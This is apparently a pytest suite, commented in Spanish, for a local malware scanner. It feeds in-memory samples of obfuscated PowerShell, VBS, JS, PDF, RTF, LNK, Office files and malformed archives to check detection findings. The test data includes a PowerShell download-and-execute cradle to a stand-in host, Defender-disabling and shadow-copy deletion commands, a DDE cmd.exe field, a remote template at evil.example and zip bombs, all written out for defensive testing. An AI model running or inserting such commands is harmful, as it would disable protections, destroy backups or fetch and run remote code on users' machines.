"""Pruebas de la fase 3: scripts, documentos y comprimidos. Todas las muestras son inofensivas
y se fabrican en memoria: texto con rasgos sospechosos, zips mal formados a propósito, etc."""

import base64
import gzip
import io
import os
import struct
import tarfile
import zipfile
import zlib
from pathlib import Path

import pytest

from pe_builder import benign_pe
from pepeav.config import Config
from pepeav.local.content import analyze_content
from pepeav.local.filetype import name_findings
from pepeav.scanner import scan_path

CFG = Config()


def run(name: str, data: bytes | str, cfg: Config = CFG):
    if isinstance(data, str):
        data = data.encode("utf-8")
    return analyze_content(name, data, cfg)


def codes(res) -> set[str]:
    return {f.code for f in res.findings}


def serious(res) -> list[tuple[str, str]]:
    return [(f.code, f.message) for f in res.findings if f.severity in ("medio", "alto")]


def make_zip(files: dict[str, bytes], compression=zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


# ============================ scripts =========================================


def test_powershell_ofuscado_y_decodifica_ejecuta():
    chars = "+".join(f"[char]{c}" for c in b"Write-Host hola")
    ps = (
        "I`nv`ok`e-E`xpr`es`si`on ($x)\n"
        f"$s = {chars}\n"
        "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SGVsbG8=')))\n"
    )
    r = run("loader.ps1", ps)
    assert {"scr_ps_backticks", "scr_ps_char", "scr_ps_decodifica_ejecuta"} <= codes(r)
    assert r.script.language == "powershell"
    assert any(f.severity == "alto" for f in r.findings)


def test_base64_largo_que_es_un_ejecutable():
    blob = base64.b64encode(b"MZ" + b"\x00" * 600).decode()
    r = run("dropper.ps1", f"$b = '{blob}'\n")
    assert "scr_b64_ejecutable" in codes(r)


def test_base64_largo_que_esconde_un_script():
    payload = ("IEX (New-Object Net.WebClient).DownloadString('http://x.example/a'); " * 3).encode("utf-16-le")
    r = run("enc.ps1", "powershell -enc " + base64.b64encode(payload).decode())
    assert {"scr_b64_script", "ps_encoded"} <= codes(r)


def test_batch_ofuscado_y_powershell_oculto():
    bat = "@echo off\n" + "%a:~3,1%%b:~7,1%" * 6 + "\npowershell -w hidden -nop -enc " + "QQ" * 20 + "\n"
    r = run("run.bat", bat)
    assert {"scr_bat_subcadenas", "ps_hidden", "ps_encoded"} <= codes(r)


def test_vbs_descargador_con_chr():
    vbs = (
        "".join(f"x = x & Chr({c})\n" for c in range(65, 90))
        + 'Set h = CreateObject("MSXML2.XMLHTTP")\nSet s = CreateObject("ADODB.Stream")\n'
        + 'Set sh = CreateObject("WScript.Shell")\nsh.Run "a.exe"\n'
    )
    r = run("d.vbs", vbs)
    assert {"scr_vbs_chr", "scr_wsh_descargador"} <= codes(r)
    assert any(f.severity == "alto" for f in r.findings)


def test_js_ofuscado():
    js = (
        "".join(f"var _0x{i:04x}=String.fromCharCode(65);\n" for i in range(12))
        + "eval(unescape('%41'));\n"
    )
    r = run("o.js", js)
    assert {"scr_js_ofuscador", "scr_js_fromcharcode", "scr_js_eval"} <= codes(r)


def test_script_encoder_vbe():
    assert "scr_codificado" in codes(run("x.vbe", b"#@~^AAAA==abc"))


def test_defender_y_ransomware_en_scripts():
    r = run("x.cmd", "Set-MpPreference -DisableRealtimeMonitoring $true\nvssadmin delete shadows /all /quiet\n")
    assert {"scr_defender", "cmd_shadow"} <= codes(r)


@pytest.mark.parametrize(
    "name,text",
    [
        ("ok.ps1", "Get-ChildItem C:\\Temp | Where-Object { $_.Length -gt 1KB } | ForEach-Object { Write-Host $_.Name }\n"),
        ("ok.bat", "@echo off\r\necho hola\r\npause\r\n"),
        ("ok.vbs", 'MsgBox "Hola, mundo"\r\n'),
        ("ok.js", "console.log('hola');\nfunction f(a){return a+1}\n"),
    ],
)
def test_scripts_normales_sin_hallazgos(name, text):
    r = run(name, text)
    assert r.findings == [], serious(r)


def test_script_en_utf16_con_bom():
    r = run("u.ps1", b"\xff\xfe" + "powershell -w hidden".encode("utf-16-le"))
    assert "ps_hidden" in codes(r)


# ============================ nombres =========================================


def test_trucos_de_nombre():
    assert [f.code for f in name_findings("factura.pdf.exe")] == ["name_doble_extension"]
    assert [f.code for f in name_findings("foto\u202egpj.exe")] == ["name_bidi"]
    assert {f.code for f in name_findings("nota.txt" + " " * 10 + ".scr")} == {"name_espacios", "name_doble_extension"}
    assert name_findings("informe.pdf") == [] and name_findings("setup.v2.exe") == []


def test_doble_extension_en_contenido():
    r = run("factura.pdf.exe", benign_pe())
    assert "name_doble_extension" in codes(r)


# ============================ PDF =============================================

PDF_OK = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"


def test_pdf_normal():
    r = run("a.pdf", PDF_OK)
    assert r.pdf is not None and r.findings == []


def test_pdf_js_con_openaction_y_launch():
    pdf = (b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R >>\nendobj\n"
           b"2 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n"
           b"3 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj\n%%EOF\n")
    r = run("a.pdf", pdf)
    assert {"pdf_js_auto", "pdf_launch"} <= codes(r)
    assert all(f.severity == "alto" for f in r.findings if f.code in ("pdf_js_auto", "pdf_launch"))


def test_pdf_nombres_en_hexadecimal():
    pdf = b"%PDF-1.7\n1 0 obj\n<< /S /J#61vaScr#69pt /JS (x) /OpenAction 1 0 R >>\nendobj\n%%EOF\n"
    r = run("a.pdf", pdf)
    assert r.pdf.keywords["JavaScript"] == 1 and r.pdf.hex_obfuscated == 1
    assert {"pdf_nombres_ofuscados", "pdf_js_auto"} <= codes(r)


def test_pdf_javascript_dentro_de_flujo_comprimido():
    body = zlib.compress(b"3 0 << /S /JavaScript /JS (app.alert) >>")
    pdf = (b"%PDF-1.5\n4 0 obj\n<< /Type /ObjStm /Filter /FlateDecode /N 1 >>\nstream\n" + body
           + b"\nendstream\nendobj\n%%EOF\n")
    r = run("a.pdf", pdf)
    assert r.pdf.object_streams_scanned == 1 and "pdf_js" in codes(r)


def test_pdf_truncado_y_enlace_a_ejecutable():
    r = run("a.pdf", b"%PDF-1.4\n1 0 obj\n<< /URI (http://x.example/setup.exe) >>\n")
    assert {"pdf_truncado", "pdf_uri_payload"} <= codes(r)


# ============================ RTF / LNK =======================================


def test_rtf_con_ecuacion_y_objupdate():
    rtf = rb"{\rtf1{\object\objemb\objupdate{\*\objclass Equation.3}{\*\objdata 0105000002000000}}}"
    r = run("a.rtf", rtf)
    assert {"rtf_equation", "rtf_objupdate", "rtf_objeto"} <= codes(r)


def test_lnk_que_lanza_powershell():
    lnk = b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 60 + b"C:\\Windows\\System32\\cmd.exe\x00 /c powershell -w hidden -nop\x00"
    r = run("doc.lnk", lnk)
    assert "lnk_interprete" in codes(r) and any(f.severity == "medio" for f in r.findings)


# ============================ Office ==========================================

CT = b'<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>'


def fake_docx(extra: dict[str, bytes] | None = None) -> bytes:
    files = {"[Content_Types].xml": CT, "word/document.xml": b"<w:document><w:body/></w:document>"}
    files.update(extra or {})
    return make_zip(files)


def test_docx_inofensivo_con_hipervinculo_externo():
    rels = (b'<Relationships><Relationship Id="r1" Type="http://x/relationships/hyperlink" '
            b'Target="https://example.org" TargetMode="External"/></Relationships>')
    r = run("a.docx", fake_docx({"word/_rels/document.xml.rels": rels}))
    assert r.office is not None and r.findings == []


def test_docx_con_plantilla_remota_dde_y_ejecutable_incrustado():
    rels = (b'<Relationships><Relationship Id="r1" Type="http://x/relationships/attachedTemplate" '
            b'Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
    doc = b'<w:document><w:p><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r></w:p></w:document>'
    r = run("a.docx", fake_docx({
        "word/_rels/document.xml.rels": rels,
        "word/document.xml": doc,
        "word/embeddings/payload.exe": b"MZ",
        "word/vbaProject.bin": b"no es un proyecto real",
    }))
    assert {"ofc_plantilla_remota", "ofc_dde", "ofc_incrustado_peligroso", "ofc_macro_en_formato_sin_macros"} <= codes(r)


def test_docx_cifrado_con_contrasena():
    msoffcrypto = pytest.importorskip("msoffcrypto")
    from msoffcrypto.format.ooxml import OOXMLFile

    out = io.BytesIO()
    OOXMLFile(io.BytesIO(fake_docx())).encrypt("secreto", out)
    r = run("a.docx", out.getvalue())
    assert "ofc_cifrado" in codes(r) and r.office.encrypted


def test_zip_con_extension_docx_que_no_es_office():
    r = run("a.docx", make_zip({"hola.txt": b"hola"}))
    assert "ofc_invalido" in codes(r) and r.archive is not None


_OFFICE = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Microsoft Office" / "root" / "Office16"


def test_xls_real_con_macros_legitimas_no_es_alarma():
    path = _OFFICE / "SAMPLES" / "SOLVSAMP.XLS"
    if not path.exists():
        pytest.skip("no está el ejemplo de Solver de Office")
    r = run(path.name, path.read_bytes())
    assert r.office.has_macros and "ofc_macros" in codes(r)
    assert serious(r) == []


# ============================ comprimidos =====================================


def test_zip_normal():
    r = run("a.zip", make_zip({"a.txt": b"hola", "sub/b.ps1": b"Write-Host hola\n"}))
    assert [m.name for m in r.archive.members] == ["a.txt", "sub/b.ps1"]
    assert all(m.hashes and m.hashes.sha256 for m in r.archive.members)
    assert {f.code for f in r.findings} <= {"arc_contenido_activo"}
    assert serious(r) == []


def _set_flag_encrypted(data: bytes) -> bytes:
    buf = bytearray(data)
    for sig, off in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        i = buf.find(sig)
        while i >= 0:
            buf[i + off] |= 0x01
            i = buf.find(sig, i + 4)
    return bytes(buf)


def test_zip_con_contrasena_y_ejecutable_es_alto():
    r = run("a.zip", _set_flag_encrypted(make_zip({"factura.exe": b"MZ" + b"\0" * 100})))
    assert r.archive.encrypted
    assert "arc_cifrado_peligroso" in codes(r) and any(f.severity == "alto" for f in r.findings)


def test_zip_con_contrasena_de_documentos_es_medio():
    r = run("a.zip", _set_flag_encrypted(make_zip({"notas.txt": b"hola"})))
    assert "arc_cifrado" in codes(r) and "arc_cifrado_peligroso" not in codes(r)


def test_zip_bomba_por_razon_de_compresion():
    cfg = Config(ratio_min_member_bytes=1024 * 1024)
    r = run("a.zip", make_zip({"bomba.bin": b"\0" * (5 * 1024 * 1024)}), cfg)
    assert "arc_bomba_razon" in codes(r)
    assert r.archive.members[0].note == "razón de compresión extrema" and r.archive.members[0].hashes is None


def test_zip_total_descomprimido_supera_el_tope():
    cfg = Config(max_archive_total_bytes=int(1.5 * 1024 * 1024))
    files = {f"m{i}.bin": os.urandom(1024 * 1024) for i in range(3)}
    r = run("a.zip", make_zip(files), cfg)
    assert "arc_no_inspeccionado" in codes(r) and "arc_incompleto" in codes(r)
    assert sum(1 for m in r.archive.members if m.hashes) == 1


def test_miembro_mas_grande_que_el_limite():
    cfg = Config(max_member_bytes=1000)
    r = run("a.zip", make_zip({"grande.bin": os.urandom(5000), "chico.bin": os.urandom(100)}), cfg)
    notes = {m.name: m.note for m in r.archive.members}
    assert notes["grande.bin"] == "demasiado grande para inspeccionar" and notes["chico.bin"] is None


def test_zip_anidado_demasiado_profundo():
    data = b"hola"
    for i in range(6):
        data = make_zip({f"nivel{i}.zip": data})
    r = run("a.zip", data)
    assert "arc_profundidad" in codes(r)
    assert serious(r)  # MEDIO por profundidad


def test_zip_anidado_normal_propaga_hallazgos_con_ruta():
    inner = make_zip({"x.ps1": "powershell -w hidden\n".encode()})
    r = run("a.zip", make_zip({"interior.zip": inner}))
    msgs = [f.message for f in r.findings if f.code == "ps_hidden"]
    assert msgs and msgs[0].startswith("[x.ps1]") is False and "[x.ps1]" in msgs[0]  # prefijo del miembro más profundo


def test_pe_disfrazado_dentro_de_zip():
    r = run("a.zip", make_zip({"foto.jpg": benign_pe()}))
    assert any(f.code == "disfrazado" and "[foto.jpg]" in f.message for f in r.findings)
    assert "arc_contenido_activo" in codes(r)


def test_zip_ruta_peligrosa():
    r = run("a.zip", make_zip({"../../evil.txt": b"x"}))
    assert "arc_ruta_peligrosa" in codes(r)


def test_zip_entradas_solapadas():
    data = bytearray(make_zip({"a.txt": b"A" * 50, "b.txt": b"B" * 50}, zipfile.ZIP_STORED))
    cds = [i for i in range(len(data)) if data[i:i + 4] == b"PK\x01\x02"]
    data[cds[1] + 42:cds[1] + 46] = struct.pack("<I", 0)  # la segunda entrada apunta a los datos de la primera
    r = run("a.zip", bytes(data))
    assert "arc_solapado" in codes(r) and any(f.severity == "alto" for f in r.findings)


def test_zip_con_tamano_declarado_falso_no_se_lee_de_mas():
    data = bytearray(make_zip({"a.txt": b"A" * 500}, zipfile.ZIP_STORED))
    cd = data.find(b"PK\x01\x02")
    data[cd + 24:cd + 28] = struct.pack("<I", 10)  # dice 10 bytes pero hay 500
    r = run("a.zip", bytes(data))
    # zipfile nunca entrega más bytes que el tamaño declarado y falla al verificar el CRC.
    assert "arc_error_lectura" in codes(r) and r.archive.members[0].hashes is None


def test_zip_danado_no_revienta():
    r = run("a.zip", b"PK\x03\x04" + b"\x99" * 100)
    assert "arc_danado" in codes(r) and r.archive is not None


def test_zip_con_muchos_archivos():
    cfg = Config(max_archive_entries=5)
    r = run("a.zip", make_zip({f"f{i}.txt": b"x" for i in range(9)}), cfg)
    assert len(r.archive.members) == 5 and "arc_muchos_archivos" in codes(r)


def test_tar_gz_con_miembros():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in {"a.txt": b"hola", "run.ps1": b"powershell -w hidden\n"}.items():
            ti = tarfile.TarInfo(name)
            ti.size = len(content)
            tf.addfile(ti, io.BytesIO(content))
    r = run("paquete.tar.gz", buf.getvalue())
    assert r.archive.format == "gzip" and [m.name for m in r.archive.members] == ["a.txt", "run.ps1"]
    assert "ps_hidden" in codes(r)


def test_tar_gz_bomba_se_corta_en_el_tope():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("bomba.bin")
        ti.size = 8 * 1024 * 1024
        tf.addfile(ti, io.BytesIO(b"\0" * ti.size))
    cfg = Config(max_archive_total_bytes=1024 * 1024, max_member_bytes=64 * 1024 * 1024)
    r = run("b.tar.gz", buf.getvalue(), cfg)
    assert "arc_bomba" in codes(r)


def test_gzip_simple_se_analiza_como_miembro():
    r = run("script.ps1.gz", gzip.compress(b"powershell -w hidden\n"))
    assert [m.name for m in r.archive.members] == ["script.ps1"] and "ps_hidden" in codes(r)


def test_gzip_bomba_simple():
    cfg = Config(max_member_bytes=1024 * 1024, ratio_min_member_bytes=100 * 1024)
    r = run("x.gz", gzip.compress(b"\0" * (6 * 1024 * 1024)), cfg)
    assert "arc_bomba_razon" in codes(r)


def test_rar_aun_no_soportado():
    r = run("a.rar", b"Rar!\x1a\x07\x00" + b"\0" * 50)
    assert "arc_no_soportado" in codes(r)


# ============================ integración con el escáner ======================


def test_escaner_carpeta_mixta(tmp_path):
    (tmp_path / "ok.txt").write_bytes(b"hola")
    (tmp_path / "mal.ps1").write_text("powershell -w hidden -nop\n")
    (tmp_path / "paquete.zip").write_bytes(make_zip({"foto.jpg": benign_pe()}))
    (tmp_path / "doc.pdf").write_bytes(PDF_OK)
    result = scan_path(tmp_path)
    by = {f.path.name: f for f in result.files}
    assert by["ok.txt"].findings == [] and by["doc.pdf"].findings == []
    assert by["mal.ps1"].script is not None and "ps_hidden" in {f.code for f in by["mal.ps1"].findings}
    assert by["paquete.zip"].archive is not None
    assert any(f.code == "disfrazado" for f in by["paquete.zip"].findings)


def test_archivo_grande_solo_hashes_y_tipo(tmp_path):
    (tmp_path / "grande.txt").write_bytes(b"x" * 5000)
    result = scan_path(tmp_path, Config(max_content_bytes=1000))
    f = result.files[0]
    assert f.hashes is not None and [x.code for x in f.findings] == ["contenido_no_analizado"]


def test_pe_grande_se_analiza_por_ruta(tmp_path):
    (tmp_path / "grande.exe").write_bytes(benign_pe())
    f = scan_path(tmp_path, Config(max_content_bytes=1000)).files[0]
    assert f.pe is not None and f.pe.import_count == 11 and f.findings == []


# ============================ calibración (falsos positivos reales) ===========


def test_powershell_legitimo_con_escapes_y_iex_suelto_no_es_alto():
    ps = 'Write-Host "linea`nsegunda`tcon tab"\nInvoke-Expression $comando\npowershell -ExecutionPolicy Bypass -File x.ps1\n'
    r = run("ok.ps1", ps)
    assert "scr_ps_backticks" not in codes(r)
    assert not any(f.severity in ("medio", "alto") for f in r.findings), serious(r)


def test_js_con_regexp_exec_y_fallback_xmlhttp_no_es_descargador():
    js = 'var m = /a(b)/.exec(s);\nvar x = new ActiveXObject("Msxml2.XMLHTTP");\n'
    assert not {"scr_wsh_descarga_ejecuta", "scr_wsh_descargador"} & codes(run("lib.js", js))


def test_pdf_con_openaction_de_zoom_no_es_ejecucion_automatica():
    pdf = b"%PDF-1.4\n1 0 obj\n<< /OpenAction [3 0 R /XYZ 0 0 0] /AA << /O 2 0 R >> >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj\n%%EOF\n"
    r = run("a.pdf", pdf)
    assert "pdf_js_auto" not in codes(r) and "pdf_js" in codes(r)
    assert not any(f.severity in ("medio", "alto") for f in r.findings)


def test_doc_de_texto_plano_es_bajo_pero_jpg_de_texto_es_medio():
    assert run("LEEME.DOC", "texto plano antiguo\r\n").findings[0].severity == "bajo"
    assert run("foto.jpg", "<html>no soy una foto</html>").findings[0].severity == "medio"


def test_extension_tecnica_de_dll_no_es_alto_pero_extension_de_imagen_si():
    assert run("modulo.pyd", benign_pe()).findings == []
    r = run("datos.bin", benign_pe())
    assert r.findings[0].code == "disfrazado" and r.findings[0].severity == "medio"
    assert run("foto.png", benign_pe()).findings[0].severity == "alto"
